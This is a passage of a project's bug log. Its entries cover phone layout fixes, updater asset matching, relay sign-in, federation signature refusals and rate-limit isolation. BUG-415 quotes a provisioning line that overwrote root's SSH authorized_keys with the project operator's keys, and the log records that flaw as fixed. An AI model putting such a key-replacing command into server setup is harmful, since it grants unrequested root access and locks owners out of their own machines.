- **Held by**: `src/gui/pages/host_node_owner_tests.rs` (`a_forwarder_on_the_network_makes_no_visitor_local_unless_the_owner_asks`: five forwarder kinds, refused without the box and taken with it; `the_owners_app_signs_in_and_reads_through_the_address_it_saved`: the page's plan, a real relay with its door, the saved address, the app's own sign-in answer and signed channel read, round 5's address refused, another key refused), `src/relay/audience_tests.rs` (`the_owners_door_takes_its_own_names_for_the_owners_key_alone`, `a_tailnet_friend_is_taken_only_when_the_owner_says_it_is_a_tailnet`, `a_bad_signature_and_a_name_not_answered_to_get_the_same_answer`, `a_reading_a_year_ahead_locks_nothing_out_unless_the_clock_held_it`, `only_https_origins_name_the_relay_unless_the_dev_switch_is_on`, `a_forwarded_client_or_a_written_address_is_never_on_the_local_network` rewritten), `host_node.rs` tests (`a_node_with_a_public_address_lists_no_loopback_name`, `a_network_node_answers_to_its_local_address`, `the_plan_tells_the_relay_who_can_connect`, `start_tests_the_planned_addresses_loopback_first`). Each seen red first (the evidence is in each test's comment).
- **Left as it is, on purpose**: with "Also answer on my local network" ticked, a headerless forwarder on the network makes its visitors local (the box says so). A clock slow at the start, set right and set back again within the hour is read as a step that did not hold, so the start returns to the slow reading. A step the clock held for the hour and then undid refuses every request until a restart (the words say so). A prober signing with its own key for a right guess is taken, as anyone is for a public name, and `server_did` and `/health` tie a relay's names together.

## BUG-406: a Tor visitor could lock a home node's owner out of his own door; the door's start-up path and the owner key's way to it were untested; a node saved before the upgrade stopped working and its share address was one it does not answer to; two review checks could not fail (FIXED 2026-11-21, found 2026-11-21)

**Found by** the targeted review of BUG-405's fix (the signed requests' round 6, 2026-11-21): all six round-6 fixes confirmed; one MEDIUM-LOW, two LOWs, two test gaps, one residual.
- **Symptom**: (1) through the owner's door the owner is 127.0.0.1, and so is every visitor a headerless forwarder on the same computer hands over (what SELF-HOSTING.md advises), and both shared the sign-in attempts a minute (relay.rs, keyed by the address from relay/mod.rs `ws_handler`) and the edge's allowances (ip_limit.rs `edge`): a visitor sending a sign-in every two seconds through the onion got the owner "Too many connection attempts" at his own door. (2) Both door tests started their own listener (`serve_relay_named` took one), so taking the door out of `run_relay` left every test green, and the end-to-end test put its own owner key in instead of the one the page hands the relay. (3) Round 5 saved a network node as `http://127.0.0.1:{port}`, which round 6's network node no longer answers to, and "Add to my servers" added the door beside that entry instead of replacing it; "Copy address to share" offered `http://127.0.0.1:{port}` for a network node with no local address found. (4) A clock slow at the start, set right and set back within the hour, drops the start back to the slow reading, so a captured request from before the restart could be taken when that clock reaches its time; the docs said "never ... whatever the wall clock does". (5) The L4 test's sign-in half was never seen red; with the old order and the new words every answer read the same, so nothing showed the signature is verified before the audience decides; the L5 "a request's time never moves the start" check sent a request refused as from the future before it reached the start.
- **Fix**: (1) every per-address count is kept per door (`audience::door_key`: the edge's bucket, and the address the sign-in attempts and new-accounts counts use). (2) `run_relay` serves through `serve_on` (the router, the owner's door from OWNER_PORT, the serve), which the test seam `serve_relay_named` now calls too, binding the door itself; the plan takes the owner key as a parameter (`plan_start_for`), `start` hands the plan's settings over by one function (`apply_env`), and the end-to-end test carries the page's identity through both to the relay's own `from_env`. (3) "Add to my servers" replaces the node's own earlier loopback entry in its place with the door, and the server in use follows (`add_to_my_servers`); the share address is the public one, else the network one, else (for this computer only) its own port, and None for a network node with no local address, where the page says so (`share_url_for`, `host_node.share_unknown`). (4) Recorded as a residual that needs control of the server's clock (signed_request.rs `StartedAt`, cryptography.md): the simple rule (keep a step once a request was taken under it) would let any stranger with a key of his own keep a wrong reading and bring back L5's lockout; the wording now says what the code does. (5) `check_at` takes the relay's clock reading, so a test stands a stranger's request inside a clock step; a test-only record of verified keys (`signed_request::was_verified`) shows the signature is verified for a refused audience.
- **Held by**: `src/relay/audience_tests.rs` (`the_owners_door_takes_its_own_names_for_the_owners_key_alone`: the door opened by `serve_on`, and the owner still signing in after the main port's allowance is spent; `a_bad_signature_and_a_name_not_answered_to_get_the_same_answer`: the verified-key record; `a_reading_a_year_ahead_locks_nothing_out_unless_the_clock_held_it`: the stranger's request during the step reaches the start and keeps nothing), `src/gui/pages/host_node_owner_tests.rs` (`the_owners_app_signs_in_and_reads_through_the_address_it_saved` through `plan_start_for`, `apply_env` and `from_env`; `add_to_my_servers_replaces_the_nodes_old_loopback_entry`; `copy_address_to_share_never_offers_a_network_nodes_loopback_port`). Each seen red first (the evidence is in each test's comment).
- **Left as it is, on purpose**: (4) above.

## BUG-407: on a phone the pages drew under Android's status bar, navigation bar and on-screen keyboard: the recovery phrase box could not be brought above the keyboard and the chat's attach button sat under the home button (FIXED 2026-11-22, found 2026-11-22)

**Found by** the operator on his OnePlus 9 Pro with the v0.1570.0 APK: "when I'm entering my 24 word recovery phrase to join on my phone I can't scroll low enough when the keyboard opens to see the text box preventing me from spelling things correctly." and, on the Chat page, "The text box is low enough that it intersects with the buttons to go back, home, and menu on my phone. Like I can't click the attach button cause of the center button that takes me back to my phones homepage."
- **Symptom**: the app gave egui the whole window. NativeActivity draws into the window's whole surface, Android lays its bars and keyboard over it, and nothing in the app read what they covered: winit 0.30 drops NativeActivity's `ContentRectChanged` event with a warning, and android-activity's NativeActivity backend has no insets. The first-run card was also 500 points wide on a 412-point phone and had no scroll, so a box under the keyboard could not be reached at all.
- **Fix**: `src/gui/visible_area.rs`: before each pass the window's covered edges are measured (the window's insets, which `android/java/.../VisibleArea.java` keeps from a listener on the root view, intersected with NativeActivity's content rect) and taken off egui's screen rectangle, so every page lays out where it can be seen; the drawing-on-change loop draws a frame when they change. `keep_in_view` scrolls a focused text box (with a line under it; for a tall box the line being typed) into view when it gains focus or the keyboard comes up over it: the setup fields, both recovery phrase boxes, the search bar, the secret fields. The first-run card fits the visible width and its steps scroll. The recovery phrase's typed words are numbered under its box (`widgets/phrase_typed.rs`), a word not on the list named by its number.
- **Held by**, each seen red first: `gui::visible_area::tests` (`covered_edges_combine_the_insets_and_the_content_rect`, red with the content rect alone: "left: CoveredPx { left: 0, top: 0, right: 0, bottom: 0 }, right: CoveredPx { left: 0, top: 80, right: 0, bottom: 900 }"; `the_frame_loop_gives_egui_only_the_visible_area`, red before the frame loop called it; `applied_edges_shrink_the_screen_and_are_remembered`, red with the screen left whole: "the screen rectangle is still Some([[0.0 0.0] - [412.0 915.0]])"); `gui::pages::chat::composer_tests::the_chat_composer_sits_above_the_phones_buttons_and_keyboard` (a 48-point navigation bar, then a 330-point keyboard, at 412 x 915; red with the screen left whole: "the chat's text box at [[29.0 878.0] - [149.5 899.1]] is under the navigation bar (from 867)"); `gui::pages::main_menu::restore_tests` (`the_focused_phrase_box_lies_above_the_keyboard` and `a_half_typed_phrase_box_is_scrolled_above_the_keyboard`, red without `keep_in_view`: "the phrase box at [[11.0 590.5] - [399.0 628.6]] is not inside the part above the keyboard [[0.0 24.0] - [412.0 585.0]]"; `the_typed_words_are_numbered_under_the_box`, red before the list: "the numbered word \" 1. legal\" is not drawn").
- **What only the phone shows**: whether this phone's Android reports the insets as expected (the run log's `[VisibleArea] covered px ...` line, `adb logcat -s HumanityOS`).

## BUG-408: a passphrase, PIN or token could only be typed behind dots, with no way to check it (FIXED 2026-11-22, found 2026-11-22)

**Found by** the operator on his phone, the same test: "I also have no way of previewing the passphrase in the encrypt your private key window. It's just the dots with encrypt or skip."
- **Symptom**: every passphrase and PIN box in the passphrase window, the protected-mode PIN and recovery phrase boxes, the stream key and the alert channels' addresses were plain hidden text boxes. On a phone keyboard a mistyped passphrase cannot be seen, and it locks the person out of their own key.
- **Fix**: one widget, `src/gui/widgets/secret_field.rs`: the box hidden by default with a drawn eye beside it (named Show / Hide for a screen reader, its hint by key) that shows the text; hidden again when the box was not drawn on the pass before (its window closed) or the app is not the window in front. Used for every one of those boxes; the passphrase window's words moved to keys (`passphrase.*`). The website's twin, `web/shared/secret-field.js`, loaded by shell.js, gives every `input[type="password"]` the same eye.
- **Held by**, each seen red first: `gui::widgets::secret_field::tests` (`the_eye_shows_the_secret_and_closing_hides_it_again`, red with the shown state kept across a closed window: "the window closed and opened again, and the secret is still shown"; `the_eye_is_named_for_a_screen_reader`, red unnamed: "the eye has no name: []"; `every_box_in_the_passphrase_window_has_the_eye`, red against the window as it was: "SetNew: no Show / Hide eye beside passphrase_input") and `scripts/tests/secret-field-web.test.js` (red before the file existed, ENOENT, and with the window's blur not hiding: "switching windows hides it again").

## BUG-409: on a phone the windows ran off the screen, Attach could not reach the phone's pictures, the recovery words lost a column and the top menu's corner buttons stood off their row (FIXED 2026-11-23, found 2026-11-23)

- **Reported**: the operator, 2026-11-23, on his OnePlus 9 Pro (412 x 915 points) with v0.1571.0: "I can't upload images because the windows aren't scaling to the phone." His screenshot: "Attach files: choose one or more" running off both edges, browsing `/data/user/0/us.united_humanity.humanityos/files`, where none of his pictures are. And: the bell with its count over the server strip's Switch or off the right edge, the "?" cut off at the edge.
- **Cause**: every window kept the width and height a desktop gave it (egui holds a window's body, not its frame, to the screen, and a body's rigid rows widen it further); the app's own folder browser is all an Android app can browse under scoped storage; the 24 recovery words were laid out in four fixed columns, the fourth past a phone's window; the help button and the bell were anchored by the size they had the frame before (at the left edge on their first frame, which a phone drawing only on change could keep) and help, a finger tall on a phone, hung below its 48-point row.
- **Fix**: `src/gui/widgets/window_fit.rs`, applied where every window is made (`layers::window`) and shown (`Fitted::show_fitted`): on a phone or any screen under 600 points every window lies inside the visible area, frame included, centred, its body scrolling. Attach on Android opens Android's document picker (`android/java/.../PickFiles.java`, `src/gui/pages/chat/attach_android.rs`). The words take the columns that fit (`widgets/phrase_cover.rs`). The corner buttons are placed from the screen and their size (`escape_menu::corner_rect`).
- **Held by**, each seen red first: `gui::widgets::window_fit::tests` (the Attach window, the passphrase window, a tall wide dialog, and every window shown fitted), `gui::pages::main_menu::restore_tests::the_recovery_phrase_card_fits_a_phone`, `gui::widgets::phrase_cover::tests::no_word_is_cut_off_on_a_phone`, `gui::pages::chat::phone_tests::the_corner_buttons_stay_in_the_primary_row`, `gui::pages::chat::attach_android::tests`, `tests/android_manifest_lint.rs` (`the_attach_picker_activity_is_private_and_waits_for_its_answer`). Only the phone proves the picker opens and sends.

## BUG-410: the phone app's updater offered the desktop's Linux binary; "Look for updates" turned off came back on at every start; the hourly check rarely came; a check while off always said up to date; one failed check ended the looking (FIXED 2026-11-27, found 2026-11-27)

- **Found**: reading the desktop updater while building the phone's own updates (the operator, 2026-11-22, asked how to update the phone app).
- **Cause**: `find_platform_asset` falls to `linux-x64` on every OS that is not Windows or macOS, Android included, so the phone app offered `HumanityOS-linux-x64` in Settings > Updates, and Download & Install would have downloaded it and tried to rename it over the process Android runs (`current_exe`). The channel lived only in memory (its own hint said so). `poll` summed the frame's time step, which the simulation caps, so on a phone that draws only on change (and a desktop that idles) an hour of clock time reached far fewer seconds. `evaluate_update` answered "up to date" for any check while the channel was off, Check now included. `poll` checked again only from Idle or UpToDate, never from Error, so a phone offline at start never looked again that run.
- **Fix**: `src/updater.rs`: `UpdateTarget` (the phone looks for the release's APK and its checksum, `src/updater/phone.rs`, never a desktop binary); `update_channel` kept in config.json; the hour measured by the clock; the channel decides only whether the app looks by itself (`check_at_start`, `poll`); a failed check tried again at the next hour.
- **Held by**, each seen red first: `updater::phone::tests` (`the_feed_parser_picks_the_apk_and_passes_over_releases_without_one`, `a_newer_release_is_offered_and_an_equal_or_older_one_is_not`), `updater::tests::turning_looking_off_stops_every_check`, `updater::tests::looking_off_is_kept_across_a_restart`.

## BUG-411: the website's Market never signed in, so its listings, reviews and new listings went nowhere (FIXED 2026-11-27, found 2026-11-27)

**Found by** the Market and Trade merge (page audit 2026-11-24, section 5 item 1), reading both pages' code before joining them on one socket.
- **Symptom**: `web/pages/market-app.js` opened its own socket and sent `identify` with the old `humanity_key` (or, with none, a made-up `viewer_...` key) and never answered the relay's identify challenge. The relay binds a socket only after that proof (Inc3b), so it dropped every frame the page sent (`listing_browse`, `listing_create`, `review_create`, ...), closed the socket after 30 seconds, and the page reconnected every 3 seconds for ever: the Classifieds never loaded and nothing a visitor posted arrived. The Trade page had the same flaw until 2026-10-10 and was fixed alone.
- **Cause**: the Market's socket code predated the identify proof and was never moved to the signed sign-in that the Trade, Tasks, Files and Organisations pages use.
- **Fix**: the merged Market signs in once, through `/shared/relay-session.js` (`marketConnect`), with the identity Chat keeps in the browser (`getPqIdentity`); listings and trades ride that one socket; with no identity the page opens no socket and says to open Chat first, with Try again.
- **Held by**: `scripts/tests/market-trades-web.test.js` (the sign-in tests, seen red against the old `market-app.js`: every socket test failed, the first at "timed out waiting for the identify_response"), and `scripts/tests/signed-request-web.test.js` ("pages/market-app.js signs in through relay-session.js").

## BUG-412: the screens rig's inventory click no longer opens or closes the container (OPEN, found 2026-11-27)

**Found by** the bedroom command center agent (in-world screens rung 3), running `just verify-screens` as a gate: 11 of 13 passed, `inventory_toggled` and `inventory_changed` failed ("\"Garage\" found before=true after=true (no change: the click did not toggle the container)"). Not caused by that work: the same rig run on the released v0.1573.0 (`node scripts/verify-screens.js --exe v0.1573.0_HumanityOS.exe --allow-other-build ...`, the same data) fails the same two checks the same way. The rig last passed 13/13 at v0.1549.0 (the journal).
- **Symptom**: the rig finds the inventory wall's "Home" container header by its drawn text, hovers it (PointingHand, so the pointer is on the row), presses and releases there; the child row "Garage" is still drawn afterwards. The web wall's link click and the tasks wall pass in the same run, so the dev IPC's events reach the screens.
- **Cause**: not found yet. Where to look: the Inventory page's container header (`src/gui/pages/inventory.rs`, the row whose click flips `("place_open", path)` in the screen's own egui memory) and what changed in it, or in the Places tree it draws, since v0.1549.0; whether the header still senses a click on its whole row; whether "Garage" is now drawn in a second place on the page (the v0.1573.0 run found the header text twice, this branch once).
- **Evidence**: this branch's run `.probe-rig/screens/runs/20261128-030146/` (manifest, before and after PNGs) in that agent's worktree.

## BUG-413: on a phone the tester's path had controls a finger could not hit, boxes the keyboard hid, Settings' words past the edge, and Skip setup entered a world a phone never builds (FIXED 2026-11-27, found 2026-11-27)

- **Reported**: the operator, 2026-11-27: "We still want to work on the phone since we need it to be usable to have people test it for us." Found by measuring every page a tester meets at his OnePlus 9 Pro (412 x 915), upright and sideways (docs/design/phone-tester-path.md).
- **Cause**: in the app, egui raises an ordinary button to the phone's touch height but not a small button (16 points: Skip setup, Back, Restore an existing account), a text box (about 24 to 30: the name, the server address, the recovery phrase box, the passphrase, the bug report's title), a clickable label (the bottom strip's What this means and Mute, 16 tall) or a one-word button's width; Settings kept its section column on a phone, leaving the sections about 200 points so their words ran past the edge; Profile's form rows squeezed their boxes to 32 points; the passphrase window's Skip ran past its edge; Profile's and the Bugs page's boxes were not brought above the keyboard; glossary cards opened only on hover; Skip setup entered the 3D world, which a phone never builds. On the website the shell's controls were 16 to 33 px (the strip's links, the footer's tab and links, the header's buttons, the tabs turned sideways) and the fixed bottom strip, footer tab and top menu lay over the box being typed in.
- **Fix**: `Theme::touch_style` and `src/gui/widgets/touch.rs` (`small_button`, `link`, `TouchField::touch`, the universal Button's least size), `visible_area::add_kept`, Settings' sections in one box across the top on a narrow screen, `form_row` stacking when narrow, wrapped button rows, glossary cards on a tap, `skip_setup` landing on the Chat page on a phone; on the website the "pointer: coarse" rules in `web/shared/theme.css` (`--touch-target` from theme.ron).
- **Held by**, each seen red first: `gui::visible_area::phone_path_tests::every_page_on_the_testers_path_fits_a_phone` (the first-run steps, the passphrase window, the tour, Settings > Account, Profile and Bugs at no fault; the other menu pages at `tests/fixtures/phone-path-budget.txt`), `tests/touch_widgets_lint.rs`, `scripts/tests/phone-web.test.js` and `just verify-phone-web` (the website's held pages at no fault). Left (screenshots on a bug report, the budgeted pages): docs/design/phone-tester-path.md.

## BUG-414: public.guide refused the same profile copy from united-humanity.us on every link up, and its log could not say why (FIXED 2026-11-27, found 2026-11-22)

**Found by** the owner branch's ninth review (2026-11-22): one federation profile copy refused on public.guide right after its update, logged "over the limits or the signature did not verify", none in the three days before. Read on 2026-11-27 (journalctl on public.guide, read only): the same copy (a key starting `deef11b5`) from united-humanity.us (`3f9ef461`), refused at 14:02:35 UTC on 2026-11-22, six seconds after v0.1570.0 started, and again on every link up since (dozens of times).
- **Cause**: v0.1570.0 carried the signed-requests round (73160dc33), which moved a profile copy's signed words from `profile_v1` to the signing domain `hum/profile/v1`. A copy signed before that never verifies again, and united-humanity.us kept such a copy for one of its accounts and sent it in its catch-up on every link up (federation.rs `send_own_copies_again`). Not round 9's federated-name rule: that refuses chat lines, in another handler with its own log line, and v0.1570.0 did not contain it (round 9 shipped in v0.1571.0). The refusal itself was right (no compatibility shims before v1.0).
- **Fix**: the refusal names which check failed (`profile_gossip_refusal`: no signature; over the limits, naming the key or the field, the name rule among them, `profile_copy::limits_refusal`; or a signature that does not verify over `hum/profile/v1`), and a server no longer sends a copy it would refuse itself: the catch-up checks each copy off the async pool and leaves out (and logs) one that would be refused. Such a copy stays held until its person's next profile save signs it again.
- **Held by**, seen red first: `relay::handlers::federation::receiving_tests::a_copy_signed_under_the_old_words_is_not_sent_and_a_refusal_says_which` (red with the catch-up keeping every copy: "the copy signed under the old words went out on link up").

## BUG-415: provision-vps.sh set up every machine as the project's own server: the operator's SSH keys replaced root's, and the project's domain and mail address were the defaults (FIXED 2026-11-28, found 2026-11-28)

**Found by** the arm64 server work, reading `scripts/provision-vps.sh` while making it pick the server build by machine type.
- **Symptom**: section 5 ran `install -m 600 "$REPO/ops/vps/operator-pubkeys.txt" /root/.ssh/authorized_keys` on every machine, so a self-hoster who followed the guide gave the project operator root SSH on their server (the two keys in `ops/vps/operator-pubkeys.txt`) and lost their own root keys; it then turned root's password login off whether or not root had a key of its own. Without a `node.env`, the domain defaulted to united-humanity.us (written into the relay's `ALLOWED_ORIGINS`, `PUBLIC_HOSTS` and `TURN_PUBLIC_HOST` and the nginx names) and the certificate's mail address to the project operator's. `scripts/node.env.example` called itself "the ENTIRE surface a self-hoster changes" while the SSH keys could not be changed at all.
- **Cause**: the script was written to rebuild united-humanity.us after the 2026-08-07 incident and became the self-hosting installer later; its defaults kept the first purpose.
- **Fix**: no built-in identity: `HUMANITY_DOMAIN` and `HUMANITY_CERT_MAIL` are required and refused, before anything changes, when missing; root's `authorized_keys` is touched only when `HUMANITY_SSH_KEYS` names a file of keys, which are ADDED (never replacing or removing one); password login goes off only once root has a key, else the script says why and leaves it on. The project's two servers keep their settings in the repo, `ops/vps/node.env.united-humanity.us` and `ops/vps/node.env.public.guide`, copied to `node.env` on a rebuild with the certificate mail line added by hand (a personal address never goes into the repo; docs/INCIDENT-PLAYBOOK.md). docs/admin/SELF-HOSTING.md says what the script does with SSH keys and how to clean up after a run from before the fix.
- **Held by**, each seen red on the script as it was: `scripts/tests/provision-identity.test.js` (the script's opening and its section 5 run under bash in a scratch machine: root's keys untouched without the setting, keys only added with it, no lockout without a key, refused without a domain or a mail address, nothing the script runs names the project's server or its operator).

## BUG-416: the headless relay's published .sha256 named dist/HumanityOS-relay-linux-x64, so the self-hosting guide's `sha256sum -c` always failed (FIXED 2026-11-28, found 2026-11-28)

**Found by** the arm64 server work, reading the v0.1574.0 release's `HumanityOS-relay-linux-x64.sha256`: `98c9537e...  dist/HumanityOS-relay-linux-x64`.
- **Cause**: the release job ran `sha256sum dist/HumanityOS-relay-linux-x64 > dist/...sha256`, so the file names the CI path; `sha256sum -c` beside a download looks for `dist/...` and fails. The scripts (provision-vps.sh, the release follower) compare the hash alone and never noticed.
- **Fix**: `.github/workflows/build-desktop.yml`, the relay job's Stage step makes the checksum inside `dist/`, so it names the bare file, for both relays (x86-64 and arm64).
- **Held by**: `scripts/tests/server-arm64.test.js`, the release job's test (it checks that "the .sha256 is made inside dist/ and names the bare file"; the test was seen red on the workflow as it was).

## BUG-417: on a phone the top menu's buttons were under a finger's size, and the phone sweep never measured them (FIXED 2026-11-28, found 2026-11-28)

**Found by** the critic's review of wave 1's seams (2026-11-28). The operator, 2026-11-27: the phone must be usable so people can test it.
- **Cause**: the top menu drew the theme's desktop sizes on a phone too: the primary row's buttons 36 points tall (Back, Forward, Aa, the categories, More) and the secondary row's tabs 30, in a 40-point row; the phone's sideways-sliding second row draws its tabs through `ui.interact`, which `Theme::touch_style` never enlarges. The phone sweep (`src/gui/phone_path_tests.rs`) skipped every control above the rows' line for the finger-size check as well as for fitting, though only fitting has the "slides sideways by design" excuse, and it drew the desktop's second row because the process-wide phone switch is off in tests.
- **Fix**: on a phone (the touch sizes on, `widgets::touch::target`) each row is exactly the touch target tall and its buttons fill it, every one at least the touch target wide too (`escape_menu::primary_height`, `secondary_height`: 44 and 44 with the default theme, so the two rows take what the desktop's 48 and 40 took and nothing under them loses room; a first try at 48 and 48 cost the turned phone's chat part of its fourth line of messages). The corner buttons fill the primary row. `rows_height`, `corner_y` and `layers::urgent_top` take the context so everything hung under the rows follows. The sweep lays its thread out as a phone (`device::set_phone_preview_here`), so it draws the phone's second row, and measures TAP on the rows too (FIT still only under them).
- **Held by**, seen red first: `gui::visible_area::phone_path_tests::every_page_on_the_testers_path_fits_a_phone` (red with the sweep changed and the menu not: the held scenes failed on the rows alone, "settings_account (held at no fault): upright: TAP: \"Aa\" is 36 x 36 points", "\"Server settings\" is 125 x 30 points", "\"More\" is 65 x 36 points"; every budget scene rose by its row faults).

## BUG-418: on a 360-point phone the Chat page hid its menus and header while typing, though they fit (FIXED 2026-11-28, found 2026-11-28)

**Found by** the critic's review of wave 1's seams (2026-11-28): the chat's phone layout and the phone tester path were built side by side.
- **Cause**: `chat/phone.rs` `typing_on_short_screen` decides whether the conversation takes the screen while the keyboard is up, weighing the bottom strip as last drawn on the page. It noted the strip only when its height was above zero, and on a phone the strip's warning steps aside while a box is typed in (bottom_strip.rs), so while typing it kept weighing the warning from before the box was tapped (about 130 points at 360 wide). The layout tests never focused the box.
- **Fix**: the strip's height is kept for the way it was drawn, typed in or not (asked as the strip asks it: a touch screen and a box with the keyboard's focus), on every frame it was drawn, zero included; while typing the choice weighs the strip as drawn while typing.
- **Held by**, seen red first: `gui::pages::chat::phone_layout_tests::typing_keeps_the_menus_where_they_fit`, the message box focused on a 360 x 780 phone and on the operator's 412 x 915 upright (the menus stay) and turned (the conversation takes the screen): "360 x 780, keyboard up: the conversation took the screen while typing, though the menus, the header, the box and four lines fit" (the list 283.5 points with 365 visible).

## BUG-419: on a phone the Ship status page promised numbers "while you are in the world", which a phone never enters (FIXED 2026-11-28, found 2026-11-28)

**Found by** the critic's review of wave 1's seams (2026-11-28): the page sits in the phone's Play row and on Play's hub.
- **Cause**: with no world running the page said "Nothing is running yet: these numbers come from your home's machines while you are in the world." on every device, breaking CLAUDE.md's hardware-notice rule on a phone, which has no 3D world yet.
- **Fix**: on a device without `Capability::World3d` the page shows the 3D world's notice (what it needs, what works instead), as Play's page does.
- **Held by**, seen red first: `gui::pages::ship_status::tests::on_a_phone_the_page_says_the_world_needs_the_desktop` (red before: the phone's page painted only the "while you are in the world" line).

## BUG-420: the website's Market had controls a finger could not hit, and no phone check looked at it (FIXED 2026-11-28, found 2026-11-28)

**Found by** the critic's review of wave 1's seams (2026-11-28): the Market merge and the website's phone path were built side by side.
- **Cause**: the section tabs (Directory to the new Sell orders) set `min-height:32px` inline, and the page's `.btn-sm` (Try again) and `.dir-toggle` (Offerings, Providers, Refresh) classes set 32 px too; all beat theme.css's touch rule, which has no weight (`:where`). The page was not in `scripts/lib/phone-path.json`.
- **Fix**: the tabs' sizes moved into a `.market-tab` class, and on a touch screen `.btn-sm`, `.dir-toggle` and `.market-tab` take `--touch-target` (a rule last in the page's style). The Market is in the phone path, held at no fault.
- **Held by**, seen red first: `just verify-phone-web` with the Market added (red before: 9 TAP faults upright, 8 sideways, "<button> \"Sell orders\" is 101 x 34", "<button> \"Try again\" is 95 x 34").

## BUG-423: the chat's input bar drew 2 points taller than it reserved, its foot under the keyboard while typing on a phone (FIXED 2026-11-28, found 2026-11-28)

**Found by** BUG-418's test, the first to measure the Chat page with its box focused and nothing standing under the bar.
- **Cause**: the bar reserves its other parts as last drawn plus the box's offer (`composer::reserve`, `box_needed`), but measured those parts as the bar less the box's ALLOCATION, which stood about 2 points over the offer. So it reserved 81.5 points and drew 83.5, and its foot went under whatever stood below: the bottom strip on most pages (unseen), the keyboard on a phone being typed in, where the strip steps aside.
- **Fix**: the parts are measured against the box's offer (`INPUT_BOX_H_ID` holds the offer), so the reservation is the bar as drawn.
- **Held by**, seen red first: `gui::pages::chat::phone_layout_tests::typing_keeps_the_menus_where_they_fit` (red once BUG-418 was fixed: "360 x 780, keyboard up: the input bar [[0.0 307.5] - [360.0 391.0]] is not inside the visible area [[0.0 24.0] - [360.0 389.0]] while typing").

## BUG-421: buying from a sell order said "Bought." when nothing changed hands (FIXED 2026-11-28, found 2026-11-28)

**Found by** the glossary pass (2026-11-28), writing the Sell Order entry from the code.
- **Cause**: the relay's fill (`storage/trading.rs` `fill_trade_order`) only records the sale: the order's count goes down and a history row is written; no items and no money move (the server holds no one's). The website's Market answered a fill with "Bought." (`market.orders.bought`) and the Buy button's hint said it "Buys".
- **Fix**: the page says the sale is recorded, that nothing has changed hands, and how to get the items, a trade with the seller (`market.orders.sale_recorded`, the old key removed; `buy_hint` says it records). The desktop has no flow that buys from sell orders.
- **Held by**, seen red first: `scripts/tests/market-trades-web.test.js` "buying from a sell order says the sale is only recorded and nothing changed hands" (red against HEAD's page in a copy of web/: actual 'Bought.').

## BUG-422: glossary marks in hover hints never showed, and the glossary check could not see them (FIXED 2026-11-28, found 2026-11-28)

**Found by** the glossary pass (2026-11-28): it marked "checksum" in the three pack download hints.
- **Cause**: a hint's words are read with t() and shown in a hover tip (`widgets/hint.rs`), which strips a mark, and a tip cannot be rested on anyway. `scripts/tests/glossary-terms.test.js` read only the t family, not `.hint("key")`, `.hint_dyn`, `.hint_below`, `.hint_dyn_below`, `with_hint(ui, "key", ..)` or a button's `(t("words"), "hint")` pair, so the marks lost there went unnoticed.
- **Fix**: the test reads those too; the hint keys carry no marks (the three pack download hints and `pulley.schematic_hint` say the term in plain words), and the directory checkbox on Privacy and Profile, whose hint was the marked paragraph drawn under it, has a short hint of its own (`privacy.directory_hint`).
- **Held by**, seen red first: the glossary test's "a key that marks glossary terms is drawn with its marks on both apps" (red on six once it read the hint readers: "src/gui/pages/settings/garments.rs:185 shows \"garment_textures.download_hint\" as a hint", the instrument and model pack hints, the pulley schematic's, and privacy.directory_does on Privacy and Profile).

## BUG-424: on a phone the update line stayed while a text box was typed in, and a downloaded or stopped update could not be hidden for the run (FIXED 2026-11-28, found 2026-11-27)

- **Reported**: the phone tester path agent (2026-11-27), then the batch critic (2026-11-28): unlike the unfinished-software warning and the folded chat footer, the update line at the bottom of every page did not step aside while a text box had the keyboard, so a tester typing a bug report sideways lost a line or two of the room above the keyboard; and Not now existed only for an offer, so a version downloaded and not installed (or a stopped download) kept the line on every page for the whole run.
- **Cause**: `src/gui/bottom_strip.rs` `draw_at` drew the line whatever `typing_on_phone` said; `Updater::offer_shown` was true for Downloading, Ready and Failed whatever Not now had said, and `hide_offer` took only an offer.
- **Fix**: the line takes `typing_on_phone` (`update_offer::draw(.., aside)`) in every step; Not now hides the offer, a waiting version and a stopped download alike until the next start (`Updater::line_step`), a download under way always shows. Found and fixed beside the phone app installing its updates by itself (docs/design/platforms.md rung A2).
- **Held by**, each seen red first: `gui::bottom_strip::update_offer::tests::on_a_phone_the_line_steps_aside_while_a_box_is_typed_in` (the operator's phone sideways, the keyboard up: "the line of an offer still takes 52 points of the 198 left"), `not_now_hides_each_step_until_the_next_start`.

## BUG-425: the desktop updater picked its binary by a name it contained, so the relay's `HumanityOS-relay-linux-x64` could pass for the Linux desktop app (FIXED 2026-11-28, found 2026-11-28)

- **Reported**: the batch critic (2026-11-28), reviewing the phone's self-update.
- **Cause**: `src/updater.rs` `find_platform_asset` took the first release asset whose name contained the platform's pattern ("linux-x64"), which `HumanityOS-relay-linux-x64` also contains (and `HumanityOS-relay-linux-arm64` will soon stand beside it). It picked the desktop binary only because GitHub lists assets in alphabetical order, where `HumanityOS-linux-x64` comes first.
- **Fix**: each platform's exact published name (`desktop_asset_name`, the `asset_name` values of .github/workflows/build-desktop.yml), matched exactly (`find_desktop_asset`); a platform no release carries gets nothing.
- **Held by**, seen red first: `updater::tests::the_desktop_takes_its_own_binary_never_the_relays` (the relay listed first, red with the old match: "the Linux desktop would have downloaded HumanityOS-relay-linux-x64").

## BUG-426: the farming golden recorded on Windows ended in another state on Linux x64 and arm64: the simulation called the platform maths library, whose last bits differ (FIXED 2026-11-28, found 2026-11-28)

**Found by** the release workflow running the relay's lib tests on Linux for the first time (`.github/workflows/build-desktop.yml`, the relay jobs on ubuntu-22.04 and ubuntu-22.04-arm, run 46221125043): `farming::golden_tests::the_garden_ends_in_the_same_state_every_run_and_in_the_recorded_one` and `a_frame_longer_than_the_interval_runs_the_whole_farm_as_one` failed on both Linux legs with the same digest, `27d6b950...`, against the recorded Windows golden `b0dde503...`.
